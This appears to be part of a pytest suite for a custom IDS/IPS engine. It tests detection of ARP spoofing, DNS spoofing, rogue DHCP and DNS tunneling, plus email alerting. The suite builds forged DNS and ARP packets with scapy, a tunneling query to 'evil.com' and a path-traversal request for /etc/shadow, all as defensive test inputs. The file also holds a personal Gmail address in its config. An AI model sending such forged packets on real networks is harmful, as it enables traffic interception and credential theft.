    # 4. Live VMware gateway MAC (different from hardcoded 00:0c:29:2e:e9:d4) must NOT trigger ARP spoofing
    for _ in range(10):
        res_arp = eng.process_raw_packet({
            "src_ip": "192.168.20.1",
            "dst_ip": "192.168.20.101",
            "proto": "ARP",
            "arp_op": 2,
            "src_mac": "00:50:56:c0:00:01",
            "dst_mac": "00:0c:29:11:22:33",
            "direction": "inbound"
        })
        assert res_arp.get("dropped") is False

    # 5. Same-subnet LAN SMB & mDNS bursts
    res_lan_smb = eng.process_raw_packet({
        "src_ip": "192.168.20.101",
        "dst_ip": "192.168.20.1",
        "src_port": 51000,
        "dst_port": 445,
        "proto": "TCP",
        "tcp_flags": "PA",
        "payload": b"\x00\x00\x00\x20"
    })
    assert res_lan_smb.get("dropped") is False

    for i in range(30):
        res_mdns = eng.process_raw_packet({
            "src_ip": "192.168.20.105",
            "dst_ip": "224.0.0.251",
            "src_port": 5353,
            "dst_port": 5353,
            "proto": "UDP",
            "payload": b"\x00\x00"
        })
        assert res_mdns.get("dropped") is False

    # 6. Router DNS (192.168.20.1) returning ISP Google Global Cache IP (110.44.112.10) for youtube.com
    pkt_yt_ggc = (
        IP(src="192.168.20.1", dst="192.168.20.101") /
        UDP(sport=53, dport=54325) /
        DNS(id=103, qr=1, ancount=1, qd=DNSQR(qname="youtube.com"), an=DNSRR(rrname="youtube.com", rdata="110.44.112.10"))
    )
    assert eng.process_scapy_packet(pkt_yt_ggc, direction="inbound") is False

    assert eng.stats["alerts_generated"] == initial_alerts
    assert eng.stats["drops_enforced"] == initial_drops


def test_post_arp_and_dns_attack_internet_continues_and_ids_clears_quarantine():
    """
    Verify:
    1. After an ARP spoofing attack, rogue MAC is recorded for self-healing and authentic traffic passes.
    2. Switching from IPS mode back to IDS mode flushes all active quarantines so traffic is never left blocked.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")

    # Simulate ARP spoofing attack
    for _ in range(4):
        eng.process_raw_packet({
            "src_ip": "192.168.20.1",
            "dst_ip": "192.168.20.101",
            "proto": "ARP",
            "arp_op": 2,
            "src_mac": "de:ad:be:ef:99:99",
            "dst_mac": "00:0c:29:eb:25:a1",
            "direction": "outbound"
        })
    assert "de:ad:be:ef:99:99" in eng.anomaly_detector.rogue_macs

    # Simulate DNS spoof quarantine of fake site 192.168.1.5
    eng.process_raw_packet({
        "src_ip": "8.8.8.8",
        "dst_ip": "192.168.20.101",
        "src_port": 53,
        "dst_port": 55555,
        "proto": "UDP",
        "direction": "inbound",
        "dns": {"qr": "response", "query": "youtube.com", "tx_id": 888, "answer_ips": ["192.168.1.5"]}
    })
    assert eng.ips_blocker.is_quarantined("192.168.1.5") is True

    # Switching to IDS mode must clear quarantine table
    eng.set_mode("ids")
    assert eng.ips_blocker.is_quarantined("192.168.1.5") is False


def test_youtube_spoofed_to_kali_192_168_1_73_blocked_while_ping_8_8_8_8_works():
    """
    Verify exact scenario from user screenshot:
    When Kali (192.168.1.73) spoofs youtube.com -> 192.168.1.73:
    1. In IPS mode, the forged DNS response (over IPv4 or IPv6 DNS server) is dropped inline.
    2. ONLY 192.168.1.73 is quarantined (so fake page cannot respond).
    3. ping 8.8.8.8 and legitimate Internet traffic from 192.168.20.101 continue working (dropped=False).
    """
    from scapy.all import IPv6, UDP, DNS, DNSQR, DNSRR
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")

    # Spoofed DNS response arriving via IPv6 DNS server (2400:1a00:0:32::165) -> 192.168.1.73
    pkt_v6_spoof = (
        IPv6(src="2400:1a00:0:32::165", dst="fe80::1") /
        UDP(sport=53, dport=54321) /
        DNS(id=777, qr=1, ancount=1, qd=DNSQR(qname="youtube.com"), an=DNSRR(rrname="youtube.com", rdata="192.168.1.73"))
    )
    assert eng.process_scapy_packet(pkt_v6_spoof, direction="inbound") is True
    assert eng.ips_blocker.is_quarantined("192.168.1.73") is True
    assert eng.ips_blocker.is_quarantined("8.8.8.8") is False

    # Accessing spoofed 192.168.1.73 from LAN client is dropped
    res_fake = eng.process_raw_packet({
        "src_ip": "192.168.20.101",
        "dst_ip": "192.168.1.73",
        "src_port": 55001,
        "dst_port": 80,
        "proto": "TCP",
        "tcp_flags": "S",
        "direction": "outbound"
    })
    assert res_fake.get("dropped") is True

    # ping 8.8.8.8 from LAN client continues working
    res_ping = eng.process_raw_packet({
        "src_ip": "192.168.20.101",
        "dst_ip": "8.8.8.8",
        "src_port": 8,
        "dst_port": 0,
        "proto": "ICMP",
        "icmp_type": 8,
        "icmp_code": 0,
        "direction": "outbound"
    })
    assert res_ping.get("dropped") is False


def test_normal_lan_dns_queries_never_hit_pcre_tunnel_rule_and_lan_stays_online():
    """
    Verify normal DNS queries from any LAN host (e.g. 192.168.20.100 -> 192.168.20.1:53)
    do NOT falsely match SID 1000060 (DNS tunneling PCRE rule) and never disconnect the LAN client.
    """
    from scapy.all import IP, UDP, DNS, DNSQR
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    initial_alerts = eng.stats["alerts_generated"]

    for domain in ("youtube.com", "www.google.com", "github.com", "example.org"):
        pkt_q = (
            IP(src="192.168.20.100", dst="192.168.20.1") /
            UDP(sport=54123, dport=53) /
            DNS(id=1001, qr=0, qd=DNSQR(qname=domain))
        )
        assert eng.process_scapy_packet(pkt_q, direction="outbound") is False

    assert eng.stats["alerts_generated"] == initial_alerts
    assert eng.ips_blocker.is_quarantined("192.168.20.100") is False

    # Actual 50-char DNS tunneling query SHOULD still trigger PCRE rule SID 1000060
    long_label = "a" * 50 + ".evil.com"
    pkt_tunnel = (
        IP(src="192.168.20.100", dst="192.168.20.1") /
        UDP(sport=54124, dport=53) /
        DNS(id=1002, qr=0, qd=DNSQR(qname=long_label))
    )
    eng.process_scapy_packet(pkt_tunnel, direction="outbound")
    assert eng.stats["alerts_generated"] > initial_alerts


def test_dns_spoofing_blocks_attacker_ip_without_disconnecting_lan_subnet():
    """
    Verify that when a specific attacker IP (e.g. 192.168.1.73 or 192.168.20.50) performs
    DNS spoofing:
    1. The forged DNS response is dropped inline.
    2. The specific attacker IP where the attack came from IS blocked/quarantined.
    3. The LAN subnet (192.168.20.0/24), victim clients (192.168.20.100/101), gateway (192.168.20.1),
       and DNS (8.8.8.8) remain 100% reachable to the Internet at all times.
    """
    from scapy.all import IP, UDP, DNS, DNSQR, DNSRR
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")

    attacker_ip = "192.168.1.73"
    fake_site_ip = "192.168.1.5"
    victim_ip = "192.168.20.100"

    # 1. Attacker sends spoofed DNS response from its own IP redirecting google.com -> fake_site_ip
    pkt_spoof = (
        IP(src=attacker_ip, dst=victim_ip) /
        UDP(sport=53, dport=54321) /
        DNS(id=4242, qr=1, ancount=1, qd=DNSQR(qname="google.com"), an=DNSRR(rrname="google.com", rdata=fake_site_ip))
    )
    assert eng.process_scapy_packet(pkt_spoof, direction="inbound") is True

    # Specific attacker IP and spoofed site IP are blocked; victim, gateway, DNS, and subnet are NOT
    assert eng.ips_blocker.is_quarantined(attacker_ip) is True
    assert eng.ips_blocker.is_quarantined(fake_site_ip) is True
    assert eng.ips_blocker.is_quarantined(victim_ip) is False
    assert eng.ips_blocker.is_quarantined("192.168.20.1") is False
    assert eng.ips_blocker.is_quarantined("8.8.8.8") is False

    # 2. Rogue local DNS server on LAN (192.168.20.50:53) even with public answer IP is blocked
    lan_attacker = "192.168.20.50"
    pkt_rogue_lan = (
        IP(src=lan_attacker, dst=victim_ip) /
        UDP(sport=53, dport=54322) /
        DNS(id=4243, qr=1, ancount=1, qd=DNSQR(qname="example.com"), an=DNSRR(rrname="example.com", rdata="93.184.216.34"))
    )
    assert eng.process_scapy_packet(pkt_rogue_lan, direction="outbound") is True
    assert eng.ips_blocker.is_quarantined(lan_attacker) is True
    assert eng.ips_blocker.is_quarantined("93.184.216.34") is False

    # 3. Legitimate LAN-to-Internet traffic for all clean LAN hosts keeps passing
    for lan_host in ("192.168.20.100", "192.168.20.101", "192.168.20.150"):
        res_net = eng.process_raw_packet({
            "src_ip": lan_host,
            "dst_ip": "142.250.190.46",
            "src_port": 55010,
            "dst_port": 443,
            "proto": "TCP",
            "tcp_flags": "S",
            "direction": "outbound"
        })
        assert res_net.get("dropped") is False


def test_dns_spoof_race_condition_never_quarantines_real_website_or_forged_8888():
    """
    Verify:
    1. When a forged DNS response (spoofing src_ip=8.8.8.8, google.com -> 192.168.1.73)
       arrives FIRST in a race condition, it is dropped and 192.168.1.73 is quarantined (not 8.8.8.8).
    2. When the real DNS response (192.168.20.1 -> 192.168.20.100, google.com -> 142.250.190.46)
       arrives SECOND, it is ALLOWED and 142.250.190.46 is NEVER quarantined.
    3. Subnets/broadcasts/victim dst_ip can never be quarantined.
    """
    from scapy.all import IP, UDP, DNS, DNSQR, DNSRR
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")

    # Client sends DNS query
    pkt_q = (
        IP(src="192.168.20.100", dst="192.168.20.1") /
        UDP(sport=55100, dport=53) /
        DNS(id=7788, qr=0, qd=DNSQR(qname="google.com"))
    )
    assert eng.process_scapy_packet(pkt_q, direction="outbound") is False

    # 1. Spoofed reply arrives FIRST with forged src_ip=8.8.8.8
    pkt_spoof_first = (
        IP(src="8.8.8.8", dst="192.168.20.100") /
        UDP(sport=53, dport=55100) /
        DNS(id=7788, qr=1, ancount=1, qd=DNSQR(qname="google.com"), an=DNSRR(rrname="google.com", rdata="192.168.1.73"))
    )
    assert eng.process_scapy_packet(pkt_spoof_first, direction="inbound") is True
    assert eng.ips_blocker.is_quarantined("192.168.1.73") is True
    assert eng.ips_blocker.is_quarantined("8.8.8.8") is False

    # 2. Real DNS reply arrives SECOND from gateway 192.168.20.1
    pkt_real_second = (
        IP(src="192.168.20.1", dst="192.168.20.100") /
        UDP(sport=53, dport=55100) /
        DNS(id=7788, qr=1, ancount=1, qd=DNSQR(qname="google.com"), an=DNSRR(rrname="google.com", rdata="142.250.190.46"))
    )
    assert eng.process_scapy_packet(pkt_real_second, direction="inbound") is False
    assert eng.ips_blocker.is_quarantined("142.250.190.46") is False

    # 3. Subnets, broadcast, and victim client are never accepted into quarantine
    eng.ips_blocker.quarantine_ip("192.168.20.0/24", reason="bad", sid=1)
    eng.ips_blocker.quarantine_ip("192.168.20.0", reason="bad", sid=1)
    eng.ips_blocker.quarantine_ip("192.168.20.255", reason="bad", sid=1)
    assert eng.ips_blocker.is_quarantined("192.168.20.0/24") is False
    assert eng.ips_blocker.is_quarantined("192.168.20.0") is False
    assert eng.ips_blocker.is_quarantined("192.168.20.255") is False


def test_facebook_spoofed_to_gateway_ip_blocks_only_spoofed_site_and_ids_is_alert_only():
    """
    Verify exact scenario from user screenshot (facebook.com spoofed to 192.168.1.76):
    1. In IPS mode:
       - Forged DNS reply (8.8.8.8 -> 192.168.20.101, facebook.com -> 192.168.1.76) is dropped.
       - 192.168.1.76 is NOT quarantined globally (NAT / dashboard 8501 / LAN internet keep working).
       - HTTP/HTTPS traffic to spoofed facebook.com / 192.168.1.76:80,443 IS blocked ("site unreachable").
       - Dashboard port 8501, ping 8.8.8.8, and other sites (google.com) continue passing uninterrupted.
    2. In IDS mode:
       - All attacks (DNS spoofing, ARP spoofing, SYN flood, SQLi, Port Scan) ONLY alert and NEVER drop/block.
    """
    from scapy.all import IP, UDP, DNS, DNSQR, DNSRR
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")

    # 1. Spoofed DNS: facebook.com -> 192.168.1.76
    pkt_fb_spoof = (
        IP(src="8.8.8.8", dst="192.168.20.101") /
        UDP(sport=53, dport=62982) /
        DNS(id=9901, qr=1, ancount=1, qd=DNSQR(qname="facebook.com"), an=DNSRR(rrname="facebook.com", rdata="192.168.1.76"))
    )
    assert eng.process_scapy_packet(pkt_fb_spoof, direction="inbound") is True
    assert eng.ips_blocker.is_quarantined("192.168.1.76") is False
    assert eng.ips_blocker.is_quarantined("8.8.8.8") is False

    # Accessing spoofed facebook.com on 192.168.1.76:443 or :80 is dropped ("site unreachable")
    res_fb_443 = eng.process_raw_packet({
        "src_ip": "192.168.20.101",
        "dst_ip": "192.168.1.76",
        "src_port": 55100,
        "dst_port": 443,
        "proto": "TCP",
        "tcp_flags": "S",
        "direction": "outbound"
    })
    assert res_fb_443.get("dropped") is True

    # Dashboard port 8501 on 192.168.1.76 still passes
    res_dash = eng.process_raw_packet({
        "src_ip": "192.168.20.101",
        "dst_ip": "192.168.1.76",
        "src_port": 55101,
        "dst_port": 8501,
        "proto": "TCP",
        "tcp_flags": "S",
        "direction": "outbound"
    })
    assert res_dash.get("dropped") is False

    # Other internet traffic (google.com / 8.8.8.8) works without interruption
    res_other = eng.process_raw_packet({
        "src_ip": "192.168.20.101",
        "dst_ip": "142.250.190.46",
        "src_port": 55102,
        "dst_port": 443,
        "proto": "TCP",
        "tcp_flags": "S",
        "direction": "outbound"
    })
    assert res_other.get("dropped") is False

    # 2. Switch to IDS mode -> clears spoofed site blocks and NEVER drops any attack
    eng.set_mode("ids")
    assert eng.ips_blocker.is_spoofed_site_traffic(dst_ip="192.168.1.76", dst_port=443, host_or_sni="facebook.com") is False

    drops_before = eng.stats["drops_enforced"]
    alerts_before = eng.stats["alerts_generated"]

    # DNS spoofing in IDS mode -> alert only, no drop
    assert eng.process_scapy_packet(pkt_fb_spoof, direction="inbound") is False
    # SQLi in IDS mode -> alert only, no drop
    res_sqli = eng.process_raw_packet({
        "src_ip": "192.168.1.73",
        "dst_ip": "192.168.20.101",
        "src_port": 44444,
        "dst_port": 80,
        "proto": "TCP",
        "tcp_flags": "PA",
        "payload": SQLI_UNION_HTTP,
        "direction": "inbound"
    })
    assert res_sqli.get("dropped") is False
    assert eng.stats["alerts_generated"] > alerts_before
    assert eng.stats["drops_enforced"] == drops_before
    assert len(eng.ips_blocker.get_quarantine_list()) == 0
    assert len(eng.ips_blocker.spoofed_site_blocks) == 0


def test_nat_configuration_preserved_across_dns_spoof_and_mode_switches():
    """
    Verify configure_lan_nat + clear_all + mode switches preserve L3 NAT topology
    and never quarantine gateway, DNS, or public internet IPs.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    eng.ips_blocker.configure_lan_nat(wan_iface="eth0", lan_iface="eth1", lan_subnet="192.168.20.0/24")
    assert eng.ips_blocker._keep_ip_forward is True
    assert eng.ips_blocker._lan_subnet == "192.168.20.0/24"

    # Spoofing a domain to a public IP must NEVER register a NETMON_IPS_SITE port block on a public IP
    eng.ips_blocker.register_spoofed_site("example.com", spoofed_ip="93.184.216.34")
    # Spoofing a domain to 192.168.1.76 blocks only 80/443 on 192.168.1.76, NOT ping/NAT/8501
    eng.ips_blocker.register_spoofed_site("facebook.com", spoofed_ip="192.168.1.76")
    assert eng.ips_blocker.is_spoofed_site_traffic(dst_ip="192.168.1.76", dst_port=443) is True
    assert eng.ips_blocker.is_spoofed_site_traffic(dst_ip="192.168.1.76", dst_port=8501) is False
    assert eng.ips_blocker.is_spoofed_site_traffic(dst_ip="8.8.8.8", dst_port=53) is False

    # Switching to IDS clears all site blocks while preserving configured LAN NAT topology
    eng.set_mode("ids")
    assert eng.ips_blocker.spoofed_site_blocks == {}
    assert eng.ips_blocker._keep_ip_forward is True
    assert eng.ips_blocker._wan_iface == "eth0"
    assert eng.ips_blocker._lan_iface == "eth1"


def test_arp_spoofing_live_gateway_local_mac_and_arpspoof_3pkts_detected_and_prevented():
    """
    Verify ARP spoofing detection & prevention covers real-world live capture edge cases:
    1. Gateway IP (192.168.20.1) has an authoritative local MAC baseline even after reset_live_arp_baselines().
    2. arpspoof/ettercap slow-rate spoofing (3 packets within 12s) is detected & dropped in IPS mode,
       blocking the rogue MAC & attacker IP (if known) while never blocking the gateway IP.
    3. Ethernet src != ARP hwsrc mismatch is detected immediately.
    4. Local interface MAC claiming a remote LAN client IP (local ettercap MitM) is detected & prevented.
    5. Switching to IDS mode clears blocked MACs and only alerts without dropping.
    """
    from scapy.all import Ether, ARP
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    eng.anomaly_detector.reset_live_arp_baselines()

    # Simulate live Linux interface discovery (192.168.20.1 -> 00:0c:29:aa:bb:cc)
    gw_mac = "00:0c:29:aa:bb:cc"
    eng.anomaly_detector.local_iface_macs["192.168.20.1"] = gw_mac
    eng.anomaly_detector.local_macs.add(gw_mac)
    eng.anomaly_detector.arp_table["192.168.20.1"] = gw_mac
    eng.anomaly_detector.arp_table["192.168.20.50"] = "de:ad:be:ef:12:34"

    # 1. Slow arpspoof (3 packets) from attacker 192.168.20.50 (de:ad:be:ef:12:34) claiming 192.168.20.1
    for _ in range(3):
        pkt_arp = Ether(src="de:ad:be:ef:12:34", dst="ff:ff:ff:ff:ff:ff") / ARP(
            op=2, hwsrc="de:ad:be:ef:12:34", psrc="192.168.20.1",
            hwdst="00:0c:29:eb:25:a1", pdst="192.168.20.101"
        )
        dropped = eng.process_scapy_packet(pkt_arp, direction="outbound")

    assert dropped is True
    assert "de:ad:be:ef:12:34" in eng.ips_blocker.blocked_macs
    assert eng.ips_blocker.is_quarantined("192.168.20.50") is True
    assert eng.ips_blocker.is_quarantined("192.168.20.1") is False

    # 2. Local ettercap MitM: local gateway MAC claiming client IP 192.168.20.101
    pkt_local_mitm = Ether(src=gw_mac, dst="ff:ff:ff:ff:ff:ff") / ARP(
        op=2, hwsrc=gw_mac, psrc="192.168.20.101",
        hwdst=gw_mac, pdst="192.168.20.1"
    )
    assert eng.process_scapy_packet(pkt_local_mitm, direction="outbound") is True

    # 3. Ethernet/ARP MAC mismatch detected immediately
    pkt_mismatch = Ether(src="aa:11:22:33:44:55", dst="ff:ff:ff:ff:ff:ff") / ARP(
        op=2, hwsrc=gw_mac, psrc="192.168.20.1",
        hwdst="00:0c:29:eb:25:a1", pdst="192.168.20.101"
    )
    assert eng.process_scapy_packet(pkt_mismatch, direction="outbound") is True
    assert "aa:11:22:33:44:55" in eng.ips_blocker.blocked_macs

    # 4. Switching to IDS clears blocked MACs and only alerts
    eng.set_mode("ids")
    assert len(eng.ips_blocker.blocked_macs) == 0
    alerts_before = eng.stats["alerts_generated"]
    assert eng.process_scapy_packet(pkt_local_mitm, direction="outbound") is False
    assert eng.stats["alerts_generated"] > alerts_before


def test_legitimate_dhcp_servers_across_subnets_allowed_while_rogue_dhcp_blocked():
    """
    Verify legitimate gateway / VMware / Hyper-V DHCP offers across any subnet
    (e.g. 172.22.16.1, 10.0.0.1, 192.168.236.254, or discovered infra DHCP servers)
    are NEVER flagged or dropped as Rogue DHCP, while actual unauthorized DHCP
    offers (e.g. 192.168.20.55) are still detected and blocked in IPS mode.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    eng.ips_blocker._infra_ips.add("172.22.16.10")

    initial_alerts = eng.stats["alerts_generated"]
    initial_drops = eng.stats["drops_enforced"]

    for legit_dhcp_ip in ("172.22.16.1", "10.0.0.1", "192.168.236.254", "172.22.16.10", "0.0.0.0"):
        res = eng.process_raw_packet({
            "src_ip": legit_dhcp_ip,
            "dst_ip": "255.255.255.255",
            "src_port": 67,
            "dst_port": 68,
            "proto": "UDP",
            "direction": "inbound",
            "payload": b"\x02\x01\x06\x00"
        })
        assert res.get("dropped") is False
        assert eng.ips_blocker.is_quarantined(legit_dhcp_ip) is False

    assert eng.stats["alerts_generated"] == initial_alerts
    assert eng.stats["drops_enforced"] == initial_drops

    # Genuine unauthorized Rogue DHCP server must still be detected and dropped
    rogue_res = eng.process_raw_packet({
        "src_ip": "192.168.20.55",
        "dst_ip": "255.255.255.255",
        "src_port": 67,
        "dst_port": 68,
        "proto": "UDP",
        "direction": "inbound",
        "payload": b"\x02\x01\x06\x00"
    })
    assert rogue_res.get("dropped") is True
    assert eng.stats["alerts_generated"] > initial_alerts
    assert eng.stats["drops_enforced"] > initial_drops


def test_email_notifier_sends_short_immediate_alert_and_deduplicates(tmp_path):
    """Verify EmailNotifier sends a concise alert to aftabalam9812345@gmail.com and deduplicates bursts."""
    import time
    from unittest.mock import patch
    from core.email_notifier import EmailNotifier
    from core.rule_parser import SuricataRule

    settings_file = tmp_path / "email_settings.json"
    notifier = EmailNotifier(
        config={
            "notifications": {
                "email": {
                    "enabled": True,
                    "recipient": "aftabalam9812345@gmail.com",
                    "smtp_host": "smtp.gmail.com",
                    "smtp_port": 587,
                    "smtp_user": "aftabalam9812345@gmail.com",
                    "smtp_password": "abcd efgh ijkl mnop",
                    "cooldown_seconds": 30,
                }
            }
        },
        settings_path=str(settings_file),
    )
    assert notifier.recipient == "aftabalam9812345@gmail.com"
    assert notifier.is_configured() is True

    rule = SuricataRule(
        'drop udp 192.168.20.50 53 -> 192.168.20.101 54321 (msg:"DNS Spoofing Detected"; classtype:bad-unknown; priority:1; sid:9000017; rev:1;)'
    )
    meta = {
        "src_ip": "192.168.20.50",
        "src_port": 53,
        "dst_ip": "192.168.20.101",
        "dst_port": 54321,
        "proto": "UDP",
    }

    sent_messages = []

    class DummySMTP:
        def __init__(self, host, port, timeout=10):
            self.host = host
            self.port = port

        def __enter__(self):
            return self

        def __exit__(self, *args):
            return False

        def ehlo(self):
            pass

        def starttls(self):
            pass

        def login(self, user, password):
            self.user = user

        def send_message(self, msg):
            sent_messages.append(msg)

    with patch("core.email_notifier.smtplib.SMTP", DummySMTP):
        queued1 = notifier.notify_attack(meta=meta, rule_obj=rule, action="blocked", mode="ips")
        # Duplicate burst from same attack + IP within cooldown should be suppressed
        queued2 = notifier.notify_attack(meta=meta, rule_obj=rule, action="blocked", mode="ips")
        for _ in range(20):
            if sent_messages:
                break
            time.sleep(0.05)

    assert queued1 is True
    assert queued2 is False
    assert len(sent_messages) == 1
    msg = sent_messages[0]
    assert msg["To"] == "aftabalam9812345@gmail.com"
    assert "CyberShield IPS" in msg["Subject"]
    assert "192.168.20.50" in msg["Subject"]
    body = msg.get_content()
    assert "SID 9000017" in body
    assert "BLOCKED" in body
    assert "192.168.20.50:53 -> 192.168.20.101:54321" in body


def test_engine_triggers_email_notifier_on_attack_detection():
    """Verify SuricataEngine invokes email_notifier immediately when an attack is detected."""
    from unittest.mock import MagicMock

    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    eng.email_notifier.notify_attack = MagicMock(return_value=True)

    # Benign traffic should NOT trigger email notification
    eng.process_raw_packet({
        "src_ip": "192.168.20.101",
        "dst_ip": "8.8.8.8",
        "src_port": 51234,
        "dst_port": 443,
        "proto": "TCP",
        "tcp_flags": "S",
        "direction": "outbound",
    })
    assert eng.email_notifier.notify_attack.call_count == 0

    # Attack packet (OWASP Path Traversal) MUST immediately trigger email notification
    eng.process_raw_packet({
        "src_ip": "203.0.113.45",
        "dst_ip": "192.168.20.101",
        "src_port": 55555,
        "dst_port": 80,
        "proto": "TCP",
        "tcp_flags": "PA",
        "direction": "inbound",
        "http": {"uri": "/etc/shadow", "method": "GET"},
        "payload": b"GET /etc/shadow HTTP/1.1\r\nHost: target\r\n\r\n",
    })
    assert eng.email_notifier.notify_attack.call_count >= 1
    call_kwargs = eng.email_notifier.notify_attack.call_args.kwargs
    assert call_kwargs["meta"]["src_ip"] == "203.0.113.45"
    assert call_kwargs["mode"] == "ips"


def test_email_notifier_falls_back_to_ssl_465_when_587_disconnects(tmp_path):
    """Verify port 587 SMTPServerDisconnected automatically falls back to SSL port 465."""
    import smtplib
    from unittest.mock import patch
    from core.email_notifier import EmailNotifier

    notifier = EmailNotifier(
        config={
            "notifications": {
                "email": {
                    "enabled": True,
                    "recipient": "aftabalam9812345@gmail.com",
                    "smtp_host": "smtp.gmail.com",
                    "smtp_port": 587,
                    "smtp_user": "aftabalam9812345@gmail.com",
                    "smtp_password": "abcd efgh ijkl mnop",
                }
            }
        },
        settings_path=str(tmp_path / "email_settings.json"),
    )

    ssl_sent = []

    def failing_587(*args, **kwargs):
        raise smtplib.SMTPServerDisconnected("Connection unexpectedly closed")

    class DummySSL:
        def __init__(self, host, port, timeout=15):
            assert port == 465

        def __enter__(self):
            return self

        def __exit__(self, *args):
            return False

        def login(self, user, password):
            pass

        def send_message(self, msg):
            ssl_sent.append(msg)

    with patch("core.email_notifier.smtplib.SMTP", failing_587), patch(
        "core.email_notifier.smtplib.SMTP_SSL", DummySSL
    ):
        ok, msg = notifier.send_test_email()

    assert ok is True
    assert len(ssl_sent) == 1
    assert notifier.emails_sent == 1










